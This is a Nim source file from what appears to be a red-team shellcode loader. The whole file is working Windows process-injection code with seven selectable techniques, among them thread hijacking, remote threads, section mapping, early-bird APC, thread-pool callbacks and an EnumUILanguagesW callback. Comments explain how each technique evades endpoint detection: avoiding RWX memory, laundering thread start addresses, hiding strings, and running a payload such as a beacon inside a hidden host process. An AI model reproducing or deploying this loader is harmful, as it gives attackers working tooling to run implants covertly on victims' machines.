## inject.nim — shellcode-injection primitives for the loader (WINDOWS-ONLY).
##
## Seven techniques, one selected at compile time via -d:technique:<name>; only
## the chosen branch is compiled. All are CLEAN-ROOM Nim written from public
## technique descriptions (section-mapping, thread-context hijack, remote-thread,
## early-bird APC) — no third-party loader source. The target process for the
## remote techniques is -d:procName:<full-path> (default notepad.exe; the
## operator should pick a plausible, already-present host for the engagement).
##
## MEMORY POSTURE. No region is ever RWX from the loader's perspective: pages are
## written while RW and flipped to RX (PAGE_EXECUTE_READ) before execution, and
## local_mapping uses a double-mapped section (one RW view to write, a second RX
## view to run — the same physical pages, so writing the RW view is visible in
## the RX view without ever marking a view writable+executable).
##
## HONESTY / REST-GAPS. A build on this host is compile-/export-verified and
## nothing more — it is a darwin/arm64 build host. Detonation is a separate
## measurement and it has happened for most of this: six of the seven techniques
## and the exe/dll/cpl formats are EXECUTED on Windows Server 2019 (build 17763),
## callback_enum is not. The numbers, the host and their limits are in
## loader/sc/README.md, "What has run, and where".
##   * early_cascade: genuine "EarlyCascade" (hijacking ntdll's user-mode shim /
##     g_pfnSE_… callback table) is Windows-build-version-specific and fragile to
##     reproduce blind. What is WIRED here is the robust, version-independent
##     EARLY-BIRD APC stand-in: queue the shellcode as a user-mode APC on the
##     spawned process's primary thread BEFORE it resumes, so it runs as the
##     thread initialises (ahead of most user-mode EDR hooks fully engaging).
##     The technique key stays `early_cascade` for driver/UI parity; the README
##     states plainly what is and is not implemented.
##   * Local section calls use the ntdll Nt* exports directly (resolved via the
##     module loader), so the syscall itself issues from inside ntdll. The
##     loader-owned indirect-syscall gadget (loader/nim/syscalls.nim) backs the
##     nim-loader sleep path only; routing these primitives through it is a noted
##     follow-up, not wired here.
##   * SetThreadContext RIP-hijack assumes x64 (amd64 build target). The CONTEXT
##     struct is imported from <windows.h> so mingw supplies its real size and
##     16-byte alignment.
##   * callback_enum: BY CONSTRUCTION the bytes are made executable and the OS is
##     the caller — but this technique has not run, here or anywhere, so the
##     RATIONALE — that the frame above the payload belongs to kernel32
##     localisation code, which is the only reason to prefer it over
##     local_mapping — is UNMEASURED and stays that way. No native x64 host WITH A
##     STACK-WALK TRAIL is available to this project: the build host is
##     darwin/arm64, the Server 2019 lab box carries no Sysmon/Fibratus trail, and
##     the other Windows host is Windows 11 on ARM64 running x64 under emulation,
##     where a thread-stack walk sees the emulator rather than a native kernel32
##     frame. An operator picking callback_enum over local_mapping is acting on an
##     argument nobody here has verified.

when not defined(windows):
  {.error: "inject is windows-only — build with --os:windows -d:mingw".}

import ../nim/strobf   ## obf() — hide the baked target path from `strings` (-d:strobf)
import ./proxyload     ## proxyProtect() — clean-stack RX flip for pool_direct (-d:proxyLoad)

const
  technique {.strdefine.} = "local_mapping"
  procName {.strdefine.}  = "C:\\Windows\\System32\\notepad.exe"
  # callback_enum ONLY: how long run() waits on the enumeration thread before
  # returning. Deliberately NOT the house INFINITE (localMapping / poolDirect) —
  # the operator chose not to block the host, and this bounds the stall. 0
  # detaches, which is meaningful for dll/xll/cpl (the host keeps the process
  # alive after run() returns) and stops the payload running at all in the `exe`
  # format, where this value is the payload's MAX LIFETIME and not a stall: an
  # EXE's whole lifetime IS run() returning (entry.nim:81-92). build.sh warns.
  callbackWaitMs {.intdefine.} = 5000

proc targetPath(): string = obf(procName)
  ## The remote-injection host path, kept out of `strings` under -d:strobf.

type
  STARTUPINFOA {.importc: "STARTUPINFOA", header: "<windows.h>", bycopy.} = object
    cb: int32
    dwFlags: uint32
    wShowWindow: uint16
  PROCESS_INFORMATION {.importc: "PROCESS_INFORMATION", header: "<windows.h>", bycopy.} = object
    hProcess: pointer
    hThread: pointer
    dwProcessId: int32
    dwThreadId: int32
  # Imported real type → correct size + DECLSPEC_ALIGN(16); we only name the two
  # fields we touch. zeroMem the full struct before use (winexec.nim lesson).
  CONTEXT {.importc: "CONTEXT", header: "<windows.h>", bycopy.} = object
    ContextFlags: uint32
    Rip: uint64

const
  MEM_COMMIT              = 0x1000'u32
  MEM_RESERVE             = 0x2000'u32
  PAGE_READWRITE          = 0x04'u32
  PAGE_EXECUTE_READ       = 0x20'u32
  PAGE_EXECUTE_READWRITE  = 0x40'u32
  SEC_COMMIT              = 0x08000000'u32
  SECTION_ALL_ACCESS      = 0x000F001F'u32
  VIEW_UNMAP              = 2'u32          # SECTION_INHERIT.ViewUnmap
  CONTEXT_CONTROL_AMD64   = 0x00100001'u32 # CONTEXT_AMD64 | CONTEXT_CONTROL
  CREATE_SUSPENDED        = 0x00000004'u32
  CREATE_NO_WINDOW        = 0x08000000'u32
  STARTF_USESHOWWINDOW    = 0x00000001'u32
  SW_HIDE                 = 0'u16
  INFINITE                = 0xFFFFFFFF'u32
  WAIT_OBJECT_0           = 0x00000000'u32
  # Same value as INFINITE and a different Win32 macro — one is a timeout
  # argument, the other a WaitForSingleObject return. Not a duplicate; do not
  # collapse them.
  WAIT_FAILED             = 0xFFFFFFFF'u32

proc GetCurrentProcess(): pointer {.importc, stdcall, header: "<windows.h>".}
proc CreateProcessA(appName, cmdLine: cstring, pa, ta: pointer, inherit: int32,
  flags: uint32, env, curDir: pointer, si: ptr STARTUPINFOA,
  pi: ptr PROCESS_INFORMATION): int32 {.importc, stdcall, header: "<windows.h>".}
proc VirtualAllocEx(h, baseAddr: pointer, size: csize_t, allocType,
  protect: uint32): pointer {.importc, stdcall, header: "<windows.h>".}
proc VirtualProtectEx(h, baseAddr: pointer, size: csize_t, newProt: uint32,
  oldProt: ptr culong): int32 {.importc, stdcall, header: "<windows.h>".}
proc WriteProcessMemory(h, baseAddr, buf: pointer, size: csize_t,
  written: ptr csize_t): int32 {.importc, stdcall, header: "<windows.h>".}
# tid is LPDWORD == `unsigned long*` under LLP64 → ptr culong, not ptr uint32
# (same lesson as camouflage.nim). We always pass nil, but the type must match.
proc CreateRemoteThread(h, sa: pointer, stack: csize_t, startAddr, param: pointer,
  flags: uint32, tid: ptr culong): pointer {.importc, stdcall, header: "<windows.h>".}
proc CreateThread(sa: pointer, stack: csize_t, startAddr, param: pointer,
  flags: uint32, tid: ptr culong): pointer {.importc, stdcall, header: "<windows.h>".}
proc QueueUserAPC(pfn, hThread: pointer, data: uint): uint32
  {.importc, stdcall, header: "<windows.h>".}
proc ResumeThread(h: pointer): uint32 {.importc, stdcall, header: "<windows.h>".}
proc GetThreadContext(h: pointer, ctx: ptr CONTEXT): int32
  {.importc, stdcall, header: "<windows.h>".}
proc SetThreadContext(h: pointer, ctx: ptr CONTEXT): int32
  {.importc, stdcall, header: "<windows.h>".}
proc WaitForSingleObject(h: pointer, ms: uint32): uint32
  {.importc, stdcall, header: "<windows.h>".}
proc CloseHandle(h: pointer): int32 {.importc, stdcall, header: "<windows.h>".}
proc TerminateProcess(h: pointer, code: uint32): int32
  {.importc, stdcall, header: "<windows.h>".}

# ntdll section APIs (ntdll is always mapped; dynlib resolves via the loader).
proc NtCreateSection(section: ptr pointer, access: uint32, objAttr: pointer,
  maxSize: ptr int64, pageProt, allocAttr: uint32, fileHandle: pointer): int32
  {.importc, stdcall, dynlib: "ntdll.dll".}
proc NtMapViewOfSection(section, process: pointer, baseAddr: ptr pointer,
  zeroBits, commitSize: uint, sectionOffset: pointer, viewSize: ptr uint,
  inherit, allocType, protect: uint32): int32
  {.importc, stdcall, dynlib: "ntdll.dll".}
proc NtUnmapViewOfSection(process, baseAddr: pointer): int32
  {.importc, stdcall, dynlib: "ntdll.dll".}

# Local (in-process) alloc/protect for pool_direct and callback_enum, plus the
# ntdll thread-pool work APIs that launder the shellcode's start address to
# ntdll!TppWorkerThread.
proc VirtualAlloc(baseAddr: pointer, size: csize_t, allocType,
  protect: uint32): pointer {.importc, stdcall, header: "<windows.h>".}
proc VirtualProtect(baseAddr: pointer, size: csize_t, newProt: uint32,
  oldProt: ptr culong): int32 {.importc, stdcall, header: "<windows.h>".}
proc TpAllocWork(work: ptr pointer, cb, ctx, env: pointer): int32
  {.importc, stdcall, dynlib: "ntdll.dll".}
proc TpPostWork(work: pointer) {.importc, stdcall, dynlib: "ntdll.dll".}
proc TpWaitForWork(work: pointer, cancelPending: int32)
  {.importc, stdcall, dynlib: "ntdll.dll".}
proc TpReleaseWork(work: pointer) {.importc, stdcall, dynlib: "ntdll.dll".}

# kernel32 UI-language enumeration — callback_enum's execution primitive. The
# REAL signature is three parameters returning BOOL:
#   BOOL EnumUILanguagesW(UILANGUAGE_ENUMPROCW, DWORD dwFlags, LONG_PTR lParam)
# The four-parameter HRESULT form that circulates in a blog post matches no
# documented Win32 export (checked against MSDN, MicrosoftDocs/sdk-api and Wine
# dlls/kernel32/locale.c) and is not what is declared here.
#
# A STATIC importc, DELIBERATELY — never GetProcAddress. The paired detection
# rule for this technique keys on the kernel32!EnumUILanguagesW IMPORT-TABLE
# entry, which is its only selector, so resolving the API dynamically would not
# be "more evasive", it would delete our own detection half. The IAT entry
# survives --camouflage, which only APPENDS benign imports and says so in its
# own honesty note (loader/nim/camouflage.nim:18-24).
#
# `lang` is LPWSTR and is typed as `ptr uint16`, NOT `pointer`. MEASURED on this
# host: mingw 14 declares the typedef as
#   typedef WINBOOL (CALLBACK *UILANGUAGE_ENUMPROCW)(LPWSTR, LONG_PTR);
# (winnls.h:842), and gcc 14 promoted -Wincompatible-pointer-types to an ERROR,
# so a `void*` first parameter fails the build outright rather than warning:
#   expected 'int (*)(short unsigned int *, long long int)'
#   but argument is of type 'int (*)(void *, long long int)'
# `ptr uint16` emits NU16* == unsigned short* == mingw's wchar_t*, which is the
# compatible type. The payload ignores both arguments (it is position-
# independent), so this is purely about satisfying the real prototype.
type UILANGUAGE_ENUMPROCW = proc (lang: ptr uint16, param: int64): int32 {.stdcall.}

proc EnumUILanguagesW(cb: UILANGUAGE_ENUMPROCW, flags: uint32,
  param: int64): int32 {.importc, stdcall, header: "<windows.h>".}
# Needed only so callbackEnum can CHECK the BOOL the thunk returned: the thunk
# runs on another thread, so its exit code is where that answer lives, and
# WaitForSingleObject already supplies the barrier to read it across threads.
proc GetExitCodeThread(h: pointer, code: ptr culong): int32
  {.importc, stdcall, header: "<windows.h>".}

proc spawnSuspended(path: string): tuple[hProc, hThread: pointer] =
  ## Launch `path` suspended and window-hidden; (nil, nil) on failure.
  var si: STARTUPINFOA
  var pi: PROCESS_INFORMATION
  zeroMem(addr si, sizeof(STARTUPINFOA))
  zeroMem(addr pi, sizeof(PROCESS_INFORMATION))
  si.cb = int32(sizeof(STARTUPINFOA))
  si.dwFlags = STARTF_USESHOWWINDOW
  si.wShowWindow = SW_HIDE
  if CreateProcessA(cstring(path), nil, nil, nil, 0,
                    CREATE_SUSPENDED or CREATE_NO_WINDOW, nil, nil,
                    addr si, addr pi) == 0:
    return (nil, nil)
  (pi.hProcess, pi.hThread)

proc writeRemoteRX(hProc: pointer, sc: seq[byte]): pointer =
  ## Alloc RW in the remote, copy the shellcode, flip to RX. nil on any failure.
  let remote = VirtualAllocEx(hProc, nil, csize_t(sc.len),
                              MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
  if remote == nil: return nil
  var written: csize_t = 0
  if WriteProcessMemory(hProc, remote, unsafeAddr sc[0], csize_t(sc.len),
                        addr written) == 0:
    return nil
  var oldProt: culong = 0
  if VirtualProtectEx(hProc, remote, csize_t(sc.len), PAGE_EXECUTE_READ,
                      addr oldProt) == 0:
    return nil
  remote

proc localRW(sc: seq[byte]): pointer =
  ## RW scratch for the in-process techniques; the RX flip stays with the caller,
  ## because pool_direct's can go through proxyProtect and callback_enum's cannot.
  ## The local counterpart of writeRemoteRX above: the never-RWX allocation
  ## posture is this module's loudest invariant (see the header, MEMORY POSTURE),
  ## and an invariant with two homes drifts.
  result = VirtualAlloc(nil, csize_t(sc.len), MEM_COMMIT or MEM_RESERVE,
                        PAGE_READWRITE)
  if result == nil: return nil
  copyMem(result, unsafeAddr sc[0], sc.len)

# --- technique: local_mapping (double-mapped RW/RX section, in-process) --------
proc localMapping(sc: seq[byte]): bool =
  var hSec: pointer = nil
  var maxSize = int64(sc.len)
  if NtCreateSection(addr hSec, SECTION_ALL_ACCESS, nil, addr maxSize,
                     PAGE_EXECUTE_READWRITE, SEC_COMMIT, nil) < 0:
    return false
  let me = GetCurrentProcess()
  var rwBase: pointer = nil
  var rwSize: uint = 0
  if NtMapViewOfSection(hSec, me, addr rwBase, 0, 0, nil, addr rwSize,
                        VIEW_UNMAP, 0, PAGE_READWRITE) < 0:
    discard CloseHandle(hSec); return false
  copyMem(rwBase, unsafeAddr sc[0], sc.len)
  var rxBase: pointer = nil
  var rxSize: uint = 0
  if NtMapViewOfSection(hSec, me, addr rxBase, 0, 0, nil, addr rxSize,
                        VIEW_UNMAP, 0, PAGE_EXECUTE_READ) < 0:
    discard NtUnmapViewOfSection(me, rwBase)
    discard CloseHandle(hSec); return false
  let th = CreateThread(nil, 0, rxBase, nil, 0, nil)
  if th == nil: return false
  discard WaitForSingleObject(th, INFINITE)
  discard CloseHandle(th)
  true

# --- technique: hijack_thread (suspended primary thread, SetThreadContext RIP) -
proc hijackThread(sc: seq[byte]): bool =
  let (hProc, hThread) = spawnSuspended(targetPath())
  if hProc == nil: return false
  let remote = writeRemoteRX(hProc, sc)
  if remote == nil:
    discard TerminateProcess(hProc, 0); return false
  var ctx: CONTEXT
  zeroMem(addr ctx, sizeof(CONTEXT))
  ctx.ContextFlags = CONTEXT_CONTROL_AMD64
  if GetThreadContext(hThread, addr ctx) == 0:
    discard TerminateProcess(hProc, 0); return false
  ctx.Rip = cast[uint64](remote)
  if SetThreadContext(hThread, addr ctx) == 0:
    discard TerminateProcess(hProc, 0); return false
  discard ResumeThread(hThread)
  true

# --- technique: remote_thread (VirtualAllocEx + WPM + CreateRemoteThread) -------
proc remoteThread(sc: seq[byte]): bool =
  let (hProc, hThread) = spawnSuspended(targetPath())
  if hProc == nil: return false
  let remote = writeRemoteRX(hProc, sc)
  if remote == nil:
    discard TerminateProcess(hProc, 0); return false
  let rt = CreateRemoteThread(hProc, nil, 0, remote, nil, 0, nil)
  if rt == nil:
    discard TerminateProcess(hProc, 0); return false
  discard ResumeThread(hThread)   # let the host process live on
  discard CloseHandle(rt)
  true

# --- technique: remote_mapping (section mapped RX into the spawned process) -----
proc remoteMapping(sc: seq[byte]): bool =
  let (hProc, hThread) = spawnSuspended(targetPath())
  if hProc == nil: return false
  var hSec: pointer = nil
  var maxSize = int64(sc.len)
  if NtCreateSection(addr hSec, SECTION_ALL_ACCESS, nil, addr maxSize,
                     PAGE_EXECUTE_READWRITE, SEC_COMMIT, nil) < 0:
    discard TerminateProcess(hProc, 0); return false
  # Write via a local RW view, then map the SAME section RX into the remote.
  var rwBase: pointer = nil
  var rwSize: uint = 0
  if NtMapViewOfSection(hSec, GetCurrentProcess(), addr rwBase, 0, 0, nil,
                        addr rwSize, VIEW_UNMAP, 0, PAGE_READWRITE) < 0:
    discard CloseHandle(hSec); discard TerminateProcess(hProc, 0); return false
  copyMem(rwBase, unsafeAddr sc[0], sc.len)
  var remBase: pointer = nil
  var remSize: uint = 0
  if NtMapViewOfSection(hSec, hProc, addr remBase, 0, 0, nil, addr remSize,
                        VIEW_UNMAP, 0, PAGE_EXECUTE_READ) < 0:
    discard NtUnmapViewOfSection(GetCurrentProcess(), rwBase)
    discard CloseHandle(hSec); discard TerminateProcess(hProc, 0); return false
  let rt = CreateRemoteThread(hProc, nil, 0, remBase, nil, 0, nil)
  if rt == nil:
    discard TerminateProcess(hProc, 0); return false
  discard ResumeThread(hThread)
  discard CloseHandle(rt)
  true

# --- technique: early_cascade (early-bird APC stand-in — see module honesty) ----
proc earlyCascade(sc: seq[byte]): bool =
  let (hProc, hThread) = spawnSuspended(targetPath())
  if hProc == nil: return false
  let remote = writeRemoteRX(hProc, sc)
  if remote == nil:
    discard TerminateProcess(hProc, 0); return false
  # Queue the APC BEFORE resuming — it fires as the primary thread initialises.
  if QueueUserAPC(remote, hThread, 0) == 0:
    discard TerminateProcess(hProc, 0); return false
  discard ResumeThread(hThread)
  true

# --- technique: pool_direct (in-process thread-pool work callback) --------------
proc poolDirect(sc: seq[byte]): bool =
  ## Run the shellcode as a thread-pool TP_WORK callback IN-PROCESS: its start
  ## address resolves to ntdll!TppWorkerThread, laundering the execution origin the
  ## same way PoolParty does — no CreateThread/CreateRemoteThread carrying a private
  ## start address, no suspended host process. The clean-room adaptation of the
  ## DLLParty thread-pool-dispatch tradecraft to the loader's seq[byte] contract;
  ## the *remote*, DLL-path variant (worker-factory enumeration + remote TP_DIRECT)
  ## lives in bof-src/dllparty. Under -d:proxyLoad the RW->RX flip is ALSO run on a
  ## pool worker (proxyProtect), for a fully thread-pool-native, clean-stack path.
  let mem = localRW(sc)
  if mem == nil: return false
  when defined(proxyLoad):
    if not proxyProtect(mem, csize_t(sc.len), PAGE_EXECUTE_READ): return false
  else:
    var oldProt: culong = 0
    if VirtualProtect(mem, csize_t(sc.len), PAGE_EXECUTE_READ, addr oldProt) == 0:
      return false
  # The shellcode entry is posted as the work callback; ntdll calls it with
  # (instance, ctx, work) in rcx/rdx/r8 — PIC shellcode ignores them and just runs.
  var work: pointer = nil
  if TpAllocWork(addr work, mem, nil, nil) < 0 or work == nil: return false
  TpPostWork(work)
  TpWaitForWork(work, 0)
  TpReleaseWork(work)
  true

# --- technique: callback_enum (kernel32 enumeration callback, in-process) ------
proc callbackEnumThunk(param: pointer): uint32 {.stdcall.} =
  ## The enumeration thread's START ADDRESS: an image-backed proc inside the
  ## loader's own .text. That is half the point — the payload's address is never
  ## a thread start address, so a start-address check sees our mapped image and
  ## not a private region.
  ##
  ## The body is deliberately NOTHING BUT the kernel32 call. It must never call
  ## `param` itself: a call instruction into the RX region is precisely the
  ## artefact this technique exists not to produce. kernel32's enumeration loop
  ## makes that call instead, which is what puts a kernel32 localisation frame
  ## directly above the payload.
  ##
  ## dwFlags = 0 is documented and correct on Vista+ (it defaults to
  ## MUI_LANGUAGE_ID | MUI_LICENSED_LANGUAGES); lParam = 0 because the payload
  ## is position-independent and ignores both callback arguments. The BOOL is
  ## returned as the thread's exit code so callbackEnum can check it.
  let enumerated = EnumUILanguagesW(cast[UILANGUAGE_ENUMPROCW](param),
                                    0'u32, 0'i64)
  if enumerated == 0: 0'u32 else: 1'u32

proc callbackEnum(sc: seq[byte]): bool =
  ## Hand the payload's address to kernel32!EnumUILanguagesW as its enumeration
  ## callback and let the OS call it. Nothing this loader contains transfers
  ## control into the executable region, and nothing carries the payload as a
  ## thread start address either (see callbackEnumThunk). What that buys — a
  ## kernel32 localisation frame directly above the payload, which none of the
  ## other six techniques produces, and which is UNMEASURED — is argued in
  ## loader/sc/README.md, "callback_enum".
  ##
  ## Memory posture: the RW half is localRW, SHARED with pool_direct. The RX
  ## flip is deliberately NOT shared — --proxy-load is pool_direct-only on every
  ## operator-facing surface that mentions it (README, "--proxy-load"), so there
  ## is no `when defined(proxyLoad)` branch here. Never RWX: written while RW,
  ## flipped to PAGE_EXECUTE_READ before the OS calls it.
  ##
  ## VirtualAlloc, NOT VirtualAllocExNuma: do NOT "fix" this back to the NUMA
  ## call later — it is a static IOC and buys nothing (README, "callback_enum").
  ##
  ## The callback is SYNCHRONOUS on the enumeration thread and fires ONCE PER
  ## INSTALLED UI LANGUAGE; nothing here guards against that, deliberately
  ## (README, "callback_enum").
  let mem = localRW(sc)
  if mem == nil: return false
  var oldProt: culong = 0
  if VirtualProtect(mem, csize_t(sc.len), PAGE_EXECUTE_READ, addr oldProt) == 0:
    return false
  # The thunk is the start address; the RX payload travels as its parameter.
  let th = CreateThread(nil, 0, cast[pointer](callbackEnumThunk), mem, 0, nil)
  if th == nil: return false
  # THE ONE PLACE WHERE "THE API REFUSED" AND "THE PAYLOAD IS STILL RUNNING"
  # LOOK ALIKE, so the three wait outcomes are ruled separately below rather
  # than collapsed. Do not "simplify" them back together.
  #
  # WAIT_TIMEOUT is NOT a failure. It is POSITIVE evidence: the thread is alive
  # and still inside the enumeration with the payload running — the EXPECTED
  # case for every payload this tree can supply (the Windows smoke payload is
  # `jmp $` and never returns; a beacon returns only at the end of the implant's
  # life). Reporting that as a failure would mark the normal path broken.
  #
  # WAIT_OBJECT_0: only a thread that actually exited carries an answer, and
  # then its exit code IS the EnumUILanguagesW BOOL. FALSE there is reported as
  # failure — the conservative reading, because kernel32 returns FALSE both when
  # it refuses or enumerates nothing AND when the callback returned FALSE to
  # stop the enumeration, and a payload that merely ran and returned 0 is
  # indistinguishable from the first.
  #
  # WAIT_FAILED — and a GetExitCodeThread that fails — are the ABSENCE of
  # evidence: the wait itself failed, typically an invalid handle, or the BOOL
  # was never recovered, so we know nothing at all about whether the payload
  # ran. Both are ruled as failure, because "unknown" is not "success" and a
  # bool that answers "did this work" must not say yes on no evidence. Hence
  # `== 0 or code == 0`, not `!= 0 and code == 0`. The retrieval branch is
  # practically unreachable — WAIT_OBJECT_0 already proves the handle was
  # valid — but every other API return in this proc has an explicit failure
  # branch and this one must not be the exception.
  #
  # The asymmetry is what makes the conservative reading free: run()'s bool is
  # advisory (entry.nim discards it), so a payload that did run reported as
  # false costs nothing operationally, while returning true would report success
  # for a payload that may never have started and hide a genuine refusal.
  let waited = WaitForSingleObject(th, uint32(callbackWaitMs))
  result = true
  if waited == WAIT_OBJECT_0:
    var code: culong = 0
    if GetExitCodeThread(th, addr code) == 0 or code == 0:
      result = false
  elif waited == WAIT_FAILED:
    result = false
  discard CloseHandle(th)

proc run*(sc: seq[byte]): bool =
  ## Dispatch to the compile-time-selected technique. Only one branch compiles.
  if sc.len == 0: return false
  when technique == "local_mapping":
    localMapping(sc)
  elif technique == "hijack_thread":
    hijackThread(sc)
  elif technique == "remote_thread":
    remoteThread(sc)
  elif technique == "remote_mapping":
    remoteMapping(sc)
  elif technique == "early_cascade":
    earlyCascade(sc)
  elif technique == "pool_direct":
    poolDirect(sc)
  elif technique == "callback_enum":
    callbackEnum(sc)
  else:
    {.error: "unknown -d:technique (want local_mapping|hijack_thread|remote_thread|remote_mapping|early_cascade|pool_direct|callback_enum): " & technique.}
